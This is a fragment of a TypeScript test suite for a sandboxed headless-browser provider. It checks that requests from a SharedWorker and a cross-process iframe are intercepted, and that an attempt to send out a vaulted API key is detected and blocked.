    const pending = provider.acquire({
      principalId: "tripwire-children",
      renderProfile: { mode: "headless-new", viewport: { width: 1280, height: 720 } },
      egressPolicy: { allowLoopbackOrigins: [top, other] },
      deadlineMs: deadline,
    });
    pending.vault?.register("api_key", SECRET, { allowedOrigins: [top] });
    ({ control } = await pending.ready);
    end = () => pending.end("completed").then(() => {});
  }, 120_000);

  afterAll(async () => {
    await end?.();
    await provider?.close();
    await new Promise<void>((r) => srv?.close(() => r()));
  });

  test("a SharedWorker and a new OOPIF's first request are paused and scanned", async () => {
    const hooked: string[] = [];
    await control.setRequestHook(async (req) => {
      hooked.push(new URL(req.url).pathname);
      return { kind: "continue" };
    });
    await control.navigate(`${top}/host`, { waitUntil: "load" });
    const deadline = Date.now() + 10_000;
    while (Date.now() < deadline && !(served.includes("/probe-shared") && exfil.length > 0)) {
      await Bun.sleep(50);
    }
    await Bun.sleep(300);
    expect(served).not.toContain("/steal");
    expect(exfil.some((e) => e.secretName === "api_key")).toBe(true);
    expect(hooked).toContain("/probe-shared");
    expect(hooked).toContain("/probe-oopif-early");
  }, 60_000);
});
